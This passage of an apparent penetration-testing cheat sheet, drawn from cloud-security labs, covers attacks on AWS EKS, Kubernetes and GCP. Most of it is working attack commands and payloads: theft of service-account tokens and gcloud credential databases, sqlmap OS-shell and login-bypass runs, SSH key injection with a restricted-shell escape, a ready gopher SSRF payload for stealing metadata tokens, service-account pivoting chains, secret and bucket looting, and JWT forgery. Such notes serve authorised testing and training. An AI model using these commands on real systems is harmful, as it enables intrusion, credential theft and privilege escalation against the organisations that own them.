kubectl exec pwn-irsa -n <namespace> -- cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token
```

### 4. Assume the role from the attacker machine — not from inside the pod
```bash
aws sts assume-role-with-web-identity \
  --role-arn <target-role-arn> \
  --role-session-name pentest \
  --web-identity-token <token> \
  --region <region>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<SessionToken>
aws sts get-caller-identity
```

> Env vars (`AWS_ROLE_ARN` / `AWS_WEB_IDENTITY_TOKEN_FILE`) never hold actual credentials — only the role ARN and a path to the JWT. The SDK does the STS exchange itself; you can replicate that exchange yourself, from anywhere, once you have the token content.
> The JWT carries only **identity** (`iss`/`sub`/`aud` claims), never permissions. AWS checks it two ways at `assume-role-with-web-identity` time: (1) signature against the OIDC provider registered in IAM (proves the cluster issued it), (2) `sub`/`aud` claims against the role's trust policy `Condition` (proves it's *that* service account). Permissions themselves come entirely from the policies attached to the assumed role.
> The token file is world-readable (0644-style) inside the container by design — kubelet can't predict which UID the app runs as, so it can't restrict to "owner only".

### Report language
- **Finding:** No admission control restricting `serviceAccountName` at pod creation — `create pods` permission allows impersonation of any IRSA-mapped service account in the namespace.
- **Fix:** Kyverno `restrict-service-account` policy (or OPA Gatekeeper equivalent) enforcing that pods may only use service accounts explicitly allow-listed per namespace/workload.

---

## EKS — RBAC Cross-Namespace Enumeration (kubectl)

```bash
kubectl auth can-i --list
kubectl auth can-i --list -n <namespace>

# High-value permissions
# pods/exec   → exec into any pod in that namespace
# secrets     → read all secrets
# pods/log    → read pod logs (may contain creds)
```

> Always check ALL custom namespaces — default/kube-system are not the only places.

---

## kubectl — Pentest Playbook

```bash
# Who am I
cat /var/run/secrets/kubernetes.io/serviceaccount/token | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep sub

# Permissions
kubectl auth can-i --list
kubectl auth can-i --list -n <namespace>
kubectl auth can-i get secrets -n kube-system
kubectl auth can-i exec pods -n analytics

# Namespace & resource discovery
kubectl get namespaces
kubectl get pods -A
kubectl get secrets -n <namespace>
kubectl get serviceaccounts -n <namespace>
kubectl get deployments -n <namespace>
kubectl get cronjobs -n <namespace>
kubectl describe pod <pod-name> -n <namespace>

# Exec
kubectl exec -it <pod> -n <namespace> -- sh
kubectl exec <pod> -n <namespace> -- env
kubectl exec <pod> -n <namespace> -- cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token

# Read secrets
kubectl get secret <name> -n <namespace> -o json
kubectl get secret <name> -n <namespace> -o jsonpath='{.data.<key>}' | base64 -d

# Logs
kubectl logs <pod> -n <namespace>
kubectl logs <pod> -n <namespace> --previous
```

---

## PostgreSQL — Connect via Unix Socket

Inside a database container, the Unix socket connection bypasses network auth.

```bash
psql -U postgres
psql -U postgres -h /var/run/postgresql
```

```sql
\l
\c <database>
\dt
SELECT * FROM users LIMIT 10;
SELECT * FROM aws_credentials;
\q
```

---

# GCP / Google Workspace

## AWS → GCP Mapping
| AWS | GCP |
|---|---|
| IAM Role | Service Account (SA) |
| `sts:AssumeRole` | `iam.serviceAccounts.actAs` / `serviceAccountTokenCreator` (impersonation) |
| IMDS `169.254.169.254` | Metadata server `metadata.google.internal` (same link-local IP, but requires `Metadata-Flavor: Google` header) |
| Instance profile credentials | SA OAuth2 access token (`/computeMetadata/v1/instance/service-accounts/<sa>/token`) |
| S3 | Cloud Storage (GCS) |
| `simulate-principal-policy` | no native equivalent — brute-force with `testIamPermissions` |

## Credentials & Setup
```bash
gcloud auth revoke --all   # clear existing sessions
gcloud auth login
```
> `gcloud` does NOT accept a bare OAuth2 access token as a login method (it wants a SA key file or user creds). If all you have is an access token (e.g. stolen from metadata server) — skip `gcloud`, hit the REST API directly with curl:
```bash
export GOOGLE_ACCESS_TOKEN=<token>
curl -H "Authorization: Bearer $GOOGLE_ACCESS_TOKEN" "https://www.googleapis.com/storage/v1/b/<bucket>/o"
```

### Post-exploitation — `gcloud`'s own local state on a compromised host
`~/.config/gcloud/` on ANY host with an active `gcloud` session is worth grabbing whole, not just grepping for obvious files:
```bash
scp user@host:~/.config/gcloud/credentials.db ./credentials.db      # OAuth refresh tokens / GCE-type pointers
scp user@host:~/.config/gcloud/access_tokens.db ./access_tokens.db  # cached short-lived access tokens
sqlite3 credentials.db "select * from credentials;"    # apt install sqlite3 if missing
```
> `"type": "gce"` in a credentials.db row means no stored secret at all — `gcloud` on that host just re-fetches from the local metadata server every call, so the row alone doesn't let you impersonate that identity remotely; you still need the metadata SSRF/RCE on that specific host to pull a live token.
> `scp` direction: `scp <source> <destination>` — `user@host:/remote/path local/path` downloads, reversed uploads. Passing a local directory as source (no filename) fails with "not a regular file", not a helpful hint about direction.

## sqlmap `--os-shell` on a GCP-hosted web app → gcloud recon
```bash
sqlmap -r <request>.req --dbms=mysql --os-shell --exclude-sysdbs --batch
```
> `--dbms=mysql` covers MariaDB too — same wire protocol/fingerprint, sqlmap has no separate MariaDB flag.
> Automatic webroot detection guesses combinations of URL path + common doc-root prefixes and can fail/loop on non-obvious layouts (e.g. URL `/app/x.php` but real root `/var/www/html/app/x.php` — an extra `html/` segment breaks the guess). If uploads keep 404ing, pass the real path directly: `--web-root=/var/www/html`.
> Once in `os-shell`, `gcloud` commands fail with `Could not create directory [$HOME/.config/gcloud]: Permission denied` — the web server user (`www-data`) has no writable `$HOME`. Prefix every gcloud call: `HOME=/tmp gcloud ...` (or `export HOME=/tmp` once per os-shell session — doesn't persist between separate `os-shell>` command invocations, must re-export or keep prefixing).

### sqlmap against a JSON-body login endpoint (auth bypass, not just data extraction)
```bash
sqlmap -u http://<target>/api/login \
  -X POST \
  --data='{"username":"admin","password":"x"}' \
  -H 'Content-Type: application/json' \
  -p username \
  --ignore-code 401 \
  --batch --risk=2 --level=2
```
> sqlmap parses JSON in `--data` automatically, but the app returning `401` on every failed-login test makes sqlmap treat ALL responses as an auth failure and abort with `not authorized (401)` before testing even starts — `--ignore-code 401` is required to make it proceed.
> `-p username` restricts testing to one field instead of trying every JSON key — cheaper, and avoids wasting requests on fields (like `password`) that may be handled separately in app code, not concatenated into SQL.
> **Time-based blind detection is unreliable through an SSH/proxychains tunnel** — added latency reads as a false "SLEEP triggered", then fails on confirmation ("false positive or unexploitable injection point detected"). Prefer manual boolean/comment-based payloads via Burp Repeater over an unstable pivot link rather than trusting sqlmap's time-based verdict.

### Stale `$PROJECT_ID`/`gcloud config` leaking across labs — always verify before REST calls
`gcloud config get-value project` returns whatever was last `gcloud config set project`'d — possibly from a PREVIOUS engagement/lab session, not your current target. A `testIamPermissions` REST call built from a stale `$PROJECT_ID` fails with a confusing 403 naming the WRONG project (e.g. `Required 'compute.instances.list' permission for 'projects/gr-proj-1'` while working in `gr-proj-8`). Always `echo $PROJECT_ID` (or explicitly `gcloud config set project <target>`) right before building a manual curl command — same class of gotcha as `auth/impersonate_service_account` leaking between sessions.

### GCE SSH key injection + restricted shell escape (`compute.instances.setMetadata`)
```bash
# Confirm the permission first
curl -s -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -X POST \
  "https://compute.googleapis.com/compute/v1/projects/<project>/zones/<zone>/instances/<instance>/testIamPermissions" \
  -d '{"permissions":["compute.instances.setMetadata"]}'

# gcloud does the keygen + metadata write + connect in one shot
gcloud compute ssh <any-username>@<instance> --zone <zone> --project <project> -- -t "bash"
```
> Lands you in `rbash` ("Restricted SSH shell: only 'gcloud help' is available") more often than not. Escape via the interactive pager's shell-escape (GTFOBins pattern — any allowed pager/editor/interpreter usually has one):
```
gcloud help
!/bin/bash
```
> Once escaped, `sudo -l` is worth an immediate check — a `dev`-style throwaway account dropped by CI/onboarding scripts sometimes has `NOPASSWD: ALL`.

## SSH Pivoting — Dynamic SOCKS5 (`-D`) vs Local Port Forward (`-L`)
```bash
ssh -N -L <local_port>:<internal_ip>:<internal_port> user@<jumpbox_ip>   # one fixed destination
ssh -N -D <local_port> user@<jumpbox_ip>                                # any destination through the tunnel
```
`-D` is strictly more useful when you don't yet know every internal host/port you'll need — it opens a general SOCKS5 proxy on `127.0.0.1:<local_port>` instead of hardwiring one route.
> To route Burp traffic (so you can intercept/modify requests, e.g. inject a WAF-bypass header) through it: **User/Project options → Connections → SOCKS Proxy** → enable, host `127.0.0.1`, port `<local_port>`. Point FoxyProxy/browser at Burp's normal listener (`127.0.0.1:8080`) as usual — Burp itself forwards onward through the SOCKS5 tunnel. Don't point the browser directly at the SOCKS5 port; that skips Burp entirely.
> For CLI tools (sqlmap, curl, gobuster): `proxychains4 <command>`, after setting `socks5 127.0.0.1 <local_port>` in `/etc/proxychains4.conf`.

## Regional Secret Manager secrets — invisible to `gcloud secrets list`
```bash
REGIONS=(asia-east1 asia-south1 europe-west1 us-central1 ...)   # full region list needed, no shortcut
for region in "${REGIONS[@]}"; do
  curl -s -H "Authorization: Bearer $TOKEN" \
    "https://secretmanager.${region}.rep.googleapis.com/v1/projects/<project-number>/locations/${region}/secrets" \
    | jq -r '.secrets[]?.name'
done
```
> `gcloud secrets list --location=<region>` does NOT work for this (`INVALID_ARGUMENT` — the flag isn't accepted this way), and `gcloud` cannot list regional secrets at all as of writing (open Google issue). Only the direct `secretmanager.<region>.rep.googleapis.com` REST endpoint works. Resource path uses **project number**, not project ID: `projects/<number>/locations/<region>/secrets/<name>`.
```bash
# Read it once found:
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://secretmanager.${region}.rep.googleapis.com/v1/projects/<number>/locations/${region}/secrets/<name>/versions/latest:access" \
  | jq -r '.payload.data' | base64 -d
```

## SSRF → GCP Metadata Server (Gopher bypass)
GCP metadata server requires header `Metadata-Flavor: Google` on every request — trivial protection against SSRF where you only control the URL/path, since the vulnerable app's HTTP client sets its own headers, not yours.

**Direct attempt fails:**
```bash
http://metadata.google.internal/computeMetadata/v1/project/project-id
# → 403 Missing Metadata-Flavor:Google header
```
> Also check deprecated `v1beta1/` — historically didn't enforce the header. Usually killed now ("Legacy Endpoints are no longer supported"), but worth the one curl.

**Metadata tree — checklist of what to pull once you have header access (SSRF-gopher, or direct if already on the VM):**
```
/computeMetadata/v1/
├── project/
│   ├── project-id
│   ├── numeric-project-id
│   └── attributes/          ← custom metadata, sometimes contains secrets/startup scripts
├── instance/
│   ├── service-accounts/
│   │   ├── default/         ← alias for the compute-default SA
│   │   │   ├── email
│   │   │   ├── scopes
│   │   │   └── token
│   │   └── <email>/token
│   ├── attributes/
│   │   └── startup-script   ← OFTEN contains hardcoded credentials/API keys
│   ├── hostname
│   ├── network-interfaces/
│   └── id
```
> `?recursive=true&alt=text` on any node dumps the whole subtree at once instead of walking it leaf by leaf.

**Gopher bypass — when the vulnerable HTTP client (curl/libcurl-based) also supports `gopher://`:** gopher writes raw bytes to a TCP socket verbatim, no header injection by the client — so you can smuggle your own headers, including `Metadata-Flavor: Google`, as part of a hand-crafted raw HTTP request.

Build it in 4 steps:
```
1. Write the raw HTTP request as plain text:
GET /computeMetadata/v1/instance/service-accounts/ HTTP/1.1
Host: metadata.google.internal
Accept: */*
Metadata-Flavor: Google
<blank line>

2. Wrap in gopher URL scheme (host:port + 1 throwaway item-type char, e.g. "x" — NOT encoded):
gopher://metadata.google.internal:80/x<raw-request>

3. URL-encode the raw-request part once (spaces → %20, \r\n → %0A):
GET%20/computeMetadata/v1/instance/service-accounts/%20HTTP/1.1%0AHost:%20metadata.google.internal%0AAccept:%20*/*%0aMetadata-Flavor:%20Google%0d%0a

4. Encode AGAIN (only the payload after the item-type char, never the gopher://host:port/x prefix)
   — compensates for the vulnerable app decoding once before handing off to curl's gopher handler.
```

Final payload dropped into the vulnerable `url=` param:
```
gopher://metadata.google.internal:80/xGET%2520/computeMetadata/v1/instance/service-accounts/%2520HTTP%252f%2531%252e%2531%250AHost:%2520metadata.google.internal%250AAccept:%2520%252a%252f%252a%250aMetadata-Flavor:%2520Google%250d%250a
```
> Common failure: forgetting the `gopher://host:port/x` prefix and only pasting the encoded payload — curl then has no scheme to parse and errors `Could not resolve host: GET%20` (it takes the first token as hostname).

**Enumerate then pull token:**
```bash
# 1. List service accounts on the VM (same payload, path = .../service-accounts/)
# 2. Pull token for a specific one (path = .../service-accounts/<sa-email>/token)
#    A VM can have multiple SAs attached with very different IAM bindings — enumerate all, don't stop at "default"
```
Response: `{"access_token":"ya29....","expires_in":3599,"token_type":"Bearer"}` — note if reflected through an HTML error page, quotes may show as `&quot;` (HTML entity) around an otherwise-clean token.

## Cloud Storage (GCS) — REST API enumeration
Once you have a bearer token (from metadata SSRF, or elsewhere) but no `gcloud` session:
```bash
# List objects in bucket
curl -H "Authorization: Bearer $GOOGLE_ACCESS_TOKEN" "https://www.googleapis.com/storage/v1/b/<bucket>/o"

# Download a specific object — use the mediaLink from the listing response directly,
# or build it: path segments need '/' encoded as %2F, alt=media returns raw content (not JSON metadata)
curl -H "Authorization: Bearer $GOOGLE_ACCESS_TOKEN" \
  "https://www.googleapis.com/download/storage/v1/b/<bucket>/o/<path%2Fto%2Fobject>?generation=<gen>&alt=media"
```
> Public-facing GCS buckets used for static site assets (`storage.googleapis.com/<bucket>/...`) often share the SAME bucket as internal/PII data — check the bucket root via API even when only specific object paths are publicly linked from the site.

### gsutil / gcloud storage — CLI quick reference
When you have an active `gcloud` session (SA keyfile or user login) — faster than hand-building REST calls.
```bash
gsutil ls gs://<bucket>/                  # list — same storage.objects.list requirement as REST, will fail identically if denied
gsutil ls gs://<bucket>/<prefix>          # list a specific "directory" inside the bucket
gsutil stat gs://<bucket>/<object>        # metadata for one object without downloading — confirms existence + size/type cheaply
gsutil cp gs://<bucket>/<object> .        # download to local file
gsutil cp gs://<bucket>/<object> -        # stream straight to stdout — useful for quick grep/less without leaving a file on disk
# gcloud storage is the newer equivalent, same permission model, interchangeable syntax:
gcloud storage ls gs://<bucket>/
```

### HMAC keys — S3-compatible auth path, separate from IAM/OAuth
GCS exposes a second, independent auth mechanism for S3-SDK compatibility: an access-key/secret-key pair tied to a SA, found in places like Secret Manager (`gcloud secrets versions access latest --secret=<name>`) as two lines — first is the `GOOG1E...` access key ID, second the secret. This is a long-lived credential, not a token exchange — doesn't show up in the usual `gcloud auth`/impersonation flow.
```bash
gsutil config -a
# prompts for Google access key ID / secret access key → writes ~/.boto [Credentials] section
```
> `gsutil` silently prefers your ACTIVE `gcloud` session over the HMAC creds you just configured (says so in its own output) — `gcloud config get-value pass_credentials_to_gsutil` defaults `True`. Must explicitly flip it: `gcloud config set pass_credentials_to_gsutil false`, otherwise `gsutil ls`/`cp` keeps running as whatever SA is active via `gcloud auth`, not the HMAC identity, and permission errors reference the wrong principal (confusing to debug — the error names your gcloud SA, not the HMAC one).
> Also check `~/.boto` on any compromised host during post-exploitation — HMAC keys sit there in plaintext, same idea as `~/.aws/credentials`.

### `roles/storage.hmacKeyAdmin` — lateral movement primitive, not just self-service
This role lets you create an HMAC key for **any** SA in the project, not just your own — a direct pivot path independent of `signJwt`/`implicitDelegation`/`actAs`. Find a target SA with interesting storage access via Cloud Asset Inventory (below), then:
```bash
curl -X POST -H "Authorization: Bearer $(gcloud auth print-access-token)" -H "Content-Type: application/json" \
  "https://storage.googleapis.com/storage/v1/projects/<project-id>/hmacKeys?serviceAccountEmail=<target-sa-email>"
```
Returns `accessId`/`secret` for the TARGET SA immediately — no impersonation chain needed. Same `gsutil config -a` + `pass_credentials_to_gsutil false` flow as above to actually use it.

## Cloud Asset Inventory — wide resource recon (`cloudasset.viewer`)
Single API that indexes ALL resources in a project (buckets, SAs, functions, snapshots, secrets, Cloud Run services) regardless of whether you hold the per-service permission to act on them — seeing a resource here does NOT imply access to it via its own API.
```bash
gcloud asset search-all-resources --scope="projects/<project-id>" --filter="NOT state:DELETED" --format="table(assetType, name)"
```
> Scan the output for `secretmanager.googleapis.com/Secret`, `storage.googleapis.com/Bucket`, and `iam.googleapis.com/ServiceAccount` entries specifically — cheapest way to build a target list for HMAC-key pivoting or secret access attempts before individually testing each service's own API.

## GCS — Bucket/Object Name Bruteforce (no listing permission)
Same split as S3: public/authenticated read on objects (`storage.objects.get`) does NOT imply listing (`storage.objects.list` / `storage.buckets.list`). If listing is denied, infer object/bucket existence from HTTP status codes.

```bash
# Unauthenticated object-name fuzzing inside a KNOWN bucket (look for backup/config files)
ffuf -w backup_files_only.txt -u https://storage.googleapis.com/<bucket>/FUZZ -mc 200 -c

# Authenticated bucket-NAME fuzzing across a project (bucket namespace is globally unique, like S3)
git clone https://github.com/RhinoSecurityLabs/GCPBucketBrute && cd GCPBucketBrute
gcpbucketbrute -k <company-keyword> -f <service-account-key.json>
# -k generates permutations (web-<kw>, tmp-<kw>, <kw>001...) · -f auths the check so you learn get vs list vs none per hit
# _pickle.PicklingError → dockerize it (see write-up), run with -v /tmp:/tmp -f /tmp/key.json
```

```bash
# Custom wordlist from target's own content — often beats generic lists for weak human-chosen passwords
cewl https://<target-page> -w wordlist.txt -m 5 --with-numbers
```

## IAM Permission Fuzzing (`testIamPermissions`)
No `simulate-principal-policy` equivalent, and `getIamPolicy` itself is a privileged permission most compromised principals lack — so permissions are discovered by guessing, not read.

```bash
# Manual check — POST a list of permission guesses, API returns the subset you actually hold
curl -X POST "https://cloudresourcemanager.googleapis.com/v1/projects/<project-id>:testIamPermissions" \
  -H "Authorization: Bearer $(gcloud auth print-access-token)" \
  -H "Content-Type: application/json" \
  --data '{"permissions": ["resourcemanager.projects.get", "artifactregistry.repositories.get", "storage.buckets.get"]}'

# Full exhaustive permission list for a resource TYPE — straight from GCP itself, best fuzzing wordlist source
gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<project-id>

# Automated brute across known roles/permissions — clone once, reuse every lab
git clone https://github.com/hac01/gcp-iam-brute.git && cd gcp-iam-brute && pip3 install -r requirements.txt
iam_brute_gcp --access-token $(gcloud auth print-access-token) --project-id <project-id> --service-account-email $(gcloud auth list --filter=status:ACTIVE --format="value(account)")
```
> Both `gcpbucketbrute.py` and `gcp-iam-brute/main.py` hardcode relative paths (`./permutations.txt`, `roles`) resolved from CWD, not script location — breaks the moment you symlink them for global use. Patched both to resolve relative to `os.path.dirname(os.path.realpath(__file__))` — must be `realpath`, not `abspath`: `abspath` does NOT follow symlinks, so `__file__` still resolves to the symlink's own location (e.g. `~/.local/bin/`) instead of the real script dir, and the data file lookup fails right where the symlink lives. Then symlinked into `~/.local/bin`:
```bash
ln -sf <path>/GCPBucketBrute/gcpbucketbrute.py ~/.local/bin/gcpbucketbrute
ln -sf <path>/gcp-iam-brute/main.py ~/.local/bin/iam_brute_gcp
```

### Alternative brute tool — `gcp_perm_checker.py` (exe-cut3 fork)
Different wordlist/format than `iam_brute_gcp` — worth running both, they don't always surface identical hits. Takes a raw token directly, no `gcloud` session needed.
```bash
git clone https://github.com/exe-cut3/gcp-permissions-checker && cd gcp-permissions-checker && pip3 install -r requirements.txt
python3 gcp_perm_checker.py --token "$(cat token.txt)" --project gr-proj-8
```
> Noise: results include harmless universal permissions every principal seems to get (`resourcemanager.projects.get`, `clientauthconfig.brands.get/list`, `logging.logEntries.create`) — filter mentally for anything beyond that baseline (dangerous SA permissions, `serviceAccountKeys.get/list`, storage/secret access) rather than treating every `[+]` line as a finding.

## Artifact Registry (GCP's ECR equivalent)
```bash
# repo → package → version(sha256 digest) hierarchy — check OLDER versions, secrets get removed between them
gcloud artifacts repositories list --project=<project-id> --format="table[box](name, format, mode, LOCATION)"
gcloud artifacts packages list --repository <repo> --location <region> --project=<project-id>
gcloud artifacts versions list --repository <repo> --location <region> --package <package> --project=<project-id>
# Also check auto-generated repos (e.g. "gcf-artifacts" for Cloud Functions Gen2 deploys) — not just the obvious one

gcloud auth configure-docker <region>-docker.pkg.dev
docker pull <region>-docker.pkg.dev/<project>/<repo>/<package>@sha256:<digest>
```

### TruffleHog on Docker images
```bash
# MUST pin the exact digest you pulled — omitting it defaults to :latest and 404s (MANIFEST_UNKNOWN)
trufflehog docker --image <region>-docker.pkg.dev/<project>/<repo>/<package>@sha256:<digest>
```
> TruffleHog only prints WHERE a secret is (file path + layer) via regex/entropy detectors — not always the full raw value, and it can miss creds entirely (wrong format/location). Always also manually walk the container:
```bash
docker run -d <image>
docker ps
docker exec -it <container-id> /bin/sh      # look around by hand — configs, app dirs, anything named *key*/*cred*
docker cp <container-id>:/path/to/keyfile.json ./keyfile.json   # pull the actual file out, don't just eyeball it in the shell
```

### Credential chaining
Each leaked SA key can have a completely different permission set. Every time you find a new key: activate it, re-run `testIamPermissions`/`gcp-iam-brute` fresh — don't assume it inherits anything from the previous one.
```bash
gcloud auth activate-service-account --key-file=<new-key>.json
gcloud config set project <project-id>
```

## Exposed .git → credential mining
Deploying by `git clone`-ing straight into the web root leaves `.git/` reachable over HTTP (`nmap -sC` flags it). `git rm`/deleting a file in a new commit does NOT remove it from history — it's still a blob in the object store.
```bash
git-dumper http://<target>/ <output-dir>   # cleaner than wget -r — reconstructs a usable working tree, not just raw .git objects
cd <target>/ && git log --all          # look across every branch, not just current
git branch -a
git log --all --diff-filter=D --summary   # find deleted files across all branches — "Delete token.json" is a huge signal
git show <commit>^:path/to/token.json > token.json   # ^ = parent commit, i.e. state BEFORE the delete
gcloud auth activate-service-account --key-file=token.json
```

## Service Account Impersonation (`serviceAccountTokenCreator`) — GCP's `sts:AssumeRole`
Critical model difference from AWS: in AWS, "who can assume role X" lives in role X's OWN trust policy. In GCP, "who can impersonate SA Y" lives in an IAM binding **on SA Y itself** (`roles/iam.serviceAccountTokenCreator`, member = your current principal) — not on your principal's policy. So recon means checking every OTHER SA's own policy for a binding that mentions you, not reading your own permissions.

```bash
# Full project IAM policy in one shot — needs resourcemanager.projects.getIamPolicy (often missing, see IAM Permission Fuzzing above)
gcloud projects get-iam-policy <project-id> --format=json > project.json

# Visualize instead of reading raw JSON bindings by hand
git clone https://github.com/hac01/iam-policy-visualize && cd iam-policy-visualize
python3 main.py project.json

# What does a custom role actually grant?
gcloud iam roles describe <CustomRoleName> --project=<project-id>

# THE key recon step: check EVERY other SA's own policy for a serviceAccountTokenCreator/serviceAccountUser
# binding naming your current principal — CustomAppDevRole-style roles often grant iam.serviceAccounts.getIamPolicy + .list for exactly this
gcloud iam service-accounts list --project=<project-id>
gcloud iam service-accounts get-iam-policy <candidate-sa-email>

# Impersonate — all subsequent gcloud commands run AS the target SA (token exchange happens transparently per-call)
gcloud config set auth/impersonate_service_account <target-sa-email>
gcloud config list
# ... do stuff ...
gcloud config unset auth/impersonate_service_account   # ALWAYS unset when done — leaks into later sessions/labs otherwise

# For curl/non-gcloud tools that need an explicit token instead of the transparent per-call exchange:
gcloud auth print-access-token --impersonate-service-account=<target-sa-email>

# What does the impersonated identity actually have?
gcloud projects get-iam-policy <project-id> --flatten="bindings[].members" \
  --format='table(bindings.role, bindings.members)' \
  --filter="bindings.members:<target-sa-email>"
```

### Implicit Delegation — multi-hop chains (`iam.serviceAccounts.implicitDelegation`)
Different right from `serviceAccountTokenCreator`: implicitDelegation on SA B lets you use B as a DELEGATE when generating a token for SA C — even without a direct tokenCreator binding on B or C. Chain: `you --(implicitDelegation)--> B --(serviceAccountTokenCreator)--> C`. `gcloud config set auth/impersonate_service_account` only handles a single hop — multi-hop needs the REST API directly:
```bash
# Recon: check EVERY SA's own get-iam-policy for implicitDelegation and tokenCreator bindings separately — the two roles can sit on different SAs in the same chain
gcloud iam service-accounts get-iam-policy <candidate-sa>

ACCESS_TOKEN=$(gcloud auth print-access-token)
curl -X POST \
  "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/<target-sa-C>:generateAccessToken?access_token=${ACCESS_TOKEN}" \
  -H "Content-Type: application/json" \
  --data '{"delegates": ["projects/-/serviceAccounts/<intermediate-sa-B>"], "scope": ["https://www.googleapis.com/auth/cloud-platform"]}'

# Validate the resulting token
curl "https://www.googleapis.com/oauth2/v3/tokeninfo?access_token=<token>"
```
> The resulting token is a bare bearer token, not a keyfile — `iam_brute_gcp`/`gcp-iam-brute` accepts `--access-token` directly for exactly this case (no `gcloud auth activate-service-account` possible without a keyfile).

### Resource-level dangerous-permission sweep across ALL service accounts in a project
Project-level `get-iam-policy` bindings (e.g. custom role `Staging2`) only tell you what's granted on the PROJECT resource. `implicitDelegation`/`signJwt`/`actAs`/`getAccessToken` are granted per-SA (on the SA-as-a-resource), invisible from project policy — must probe every SA found in the project bindings individually via `iam.googleapis.com`, not `cloudresourcemanager.googleapis.com`:
```bash
for sa in $(cat serviceaccounts.txt); do
  curl -s -X POST -H "Authorization: Bearer $(gcloud auth print-access-token)" \
    -H "Content-Type: application/json" \
    -d '{"permissions": ["iam.serviceAccounts.getAccessToken","iam.serviceAccounts.signJwt","iam.serviceAccounts.implicitDelegation","iam.serviceAccounts.actAs"]}' \
    "https://iam.googleapis.com/v1/projects/-/serviceAccounts/$sa:testIamPermissions"
done
```
> Re-run this SAME loop with each new token you pivot to (`Authorization: Bearer $newtoken`) — each hop can unlock a *different* dangerous permission on a *different* SA than the one that got you there. One compromised key here chained through 4 separate SAs (staging → implicitDelegation → sql-424 → generateAccessToken(delegate) → analytics → signJwt → platform-middleware).

### `signJwt` — sign arbitrary claims as target SA (stronger than a single `generateAccessToken` hop)
Grants the right to have Google sign a JWT claiming to be issued by the target SA, using Google's own key for that SA — you never see or hold the private key.
```bash
export IAT=$(date +%s); export EXP=$(($IAT + 3600))
cat > claims.json <<EOF
{"iss": "<target-sa-email>", "scope": "https://www.googleapis.com/auth/cloud-platform", "aud": "https://oauth2.googleapis.com/token", "exp": $EXP, "iat": $IAT}
EOF

gcloud iam service-accounts sign-jwt claims.json signed-jwt.txt \
  --iam-account=<target-sa-email> --access-token-file token.txt   # token.txt = access token of the SA that HAS signJwt on the target

# Exchange the signed JWT for a real access token of the target SA (RFC 7523 jwt-bearer grant — same flow gcloud uses internally for keyfile auth)
curl -s -X POST https://oauth2.googleapis.com/token \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:jwt-bearer&assertion=$(cat signed-jwt.txt)" | jq -r .access_token
```

## Cloud Functions — source code retrieval
```bash
curl -H "Authorization: Bearer <token>" \
  "https://cloudfunctions.googleapis.com/v1/projects/<project-id>/locations/-/functions"
```
> The `sourceUploadUrl` field in the response is a write-only upload target used during deployment — curling it does NOT return the source. Get the actual code via the auto-created, predictably-named source bucket instead: `gcf-sources-<project-build-number>-<region>` (build number comes from `buildName` in the same response). List/download it exactly like any other GCS bucket (see Cloud Storage REST enumeration above) — check every version, older ones may differ from current.
> Gotcha: quote the whole download URL as ONE string in curl — manually backslash-escaping `?`/`&` outside quotes breaks the query string and GCS returns `"Only media downloads requests can be sent to /download/*"` instead of the file.

## Cloud Source Repositories (GCP's CodeCommit equivalent)
```bash
gcloud source repos list --project=<project-id>
gcloud source repos clone <repo-name> --project=<project-id>
```
> Same lesson as SharePoint/Wiki hunting in AWS engagements — internal docs/guides repos are a prime source of hardcoded DB connection strings and credentials.

## Secret Manager (GCP's Secrets Manager equivalent)
```bash
gcloud secrets list --project=<project-id>                                    # needs secretmanager.secrets.list
gcloud secrets versions access latest --secret=<secret-name> --project=<id>    # needs secretmanager.versions.get/access
```
> Secret NAMES alone are a recon signal — `retail-db-backup-clone`/`customer-app-backend` style naming tells you which SQL instance each credential pairs with before you even read the value. Multiple secrets often map 1:1 to multiple SQL instances in the same project — read `gcloud sql instances list` alongside this to match cred → correct instance (don't assume, cross-check DATABASE_VERSION: MySQL vs PostgreSQL dictates `mysql` vs `psql` client too).

## Cloud SQL
```bash
gcloud sql instances list --project=<project-id>   # needs roles/cloudsql.viewer — metadata only (IP, name), not data access
PGPASSWORD='<password>' psql -h <instance-ip> -U <user> -p 5432 -d postgres -w
mysql -h <instance-ip> -P 3306 -u <user> -p'<password>'   # MYSQL_* in DATABASE_VERSION → mysql client, not psql
```
> Public IP reachable directly from the internet only if the instance's authorized networks allow it — worth checking regardless, cheap to try.
> Connection snippets found in internal docs/wikis sometimes show `-h $instance-name` (looks like a shell var, isn't one) instead of a real IP — cross-check the actual instance name/IP against `gcloud sql instances list` output rather than trusting the doc literally.

### Credentials leaked in instance `userLabels` (`gcloud sql instances describe`)
Labels are plain metadata with no access control separate from the resource itself — anyone who can `describe` the instance (just `cloudsql.instances.get`, no data-plane permission) sees every label, including ones a dev misused as secret storage:
```bash
gcloud sql instances describe <instance> --project=<id> --format=json | jq '.settings.userLabels'
# password often hex-encoded to survive the labels charset restriction (labels reject many special chars):
echo "<hex-string>" | xxd -r -p
```
Same class of mistake as AWS EC2 tags or k8s annotations used for secrets — always dump labels on any resource `describe`, not just the fields you expect to be interesting.

---

# Web / Node.js Attacks

## gobuster — wildcard/redirect false positives
```bash
gobuster dir -u http://<target>/ -w <wordlist> -t 50 -k
# → "the server returns a status code that matches ... for non existing urls ... exclude the response length"
gobuster dir -u http://<target>/ -w <wordlist> -t 50 -k --exclude-length <N>
```
> SPA/Next.js-style apps often 307-redirect EVERY unknown path to `/login` with the same fixed body length — gobuster's wildcard detector catches this and refuses to run until you exclude that length explicitly (it printed the length in the warning, just copy it).

## JWT — Unverified Signature / Client-Trusted Claims
If the backend decodes a JWT to read claims but doesn't verify the signature (or verifies with a different secret than it signs with), any client-modified claim is trusted as-is — no secret key needed to forge it:
```
1. Decode the cookie/token at jwt.io (or `python3 -c "import base64,json;print(json.loads(base64.urlsafe_b64decode('<payload_b64>'+'=='*4)))"`)
2. Edit claims (e.g. "role":"user" → "role":"admin")
3. Re-encode, drop it back in as the cookie — signature can be garbage/empty, doesn't matter if server never checks it
```
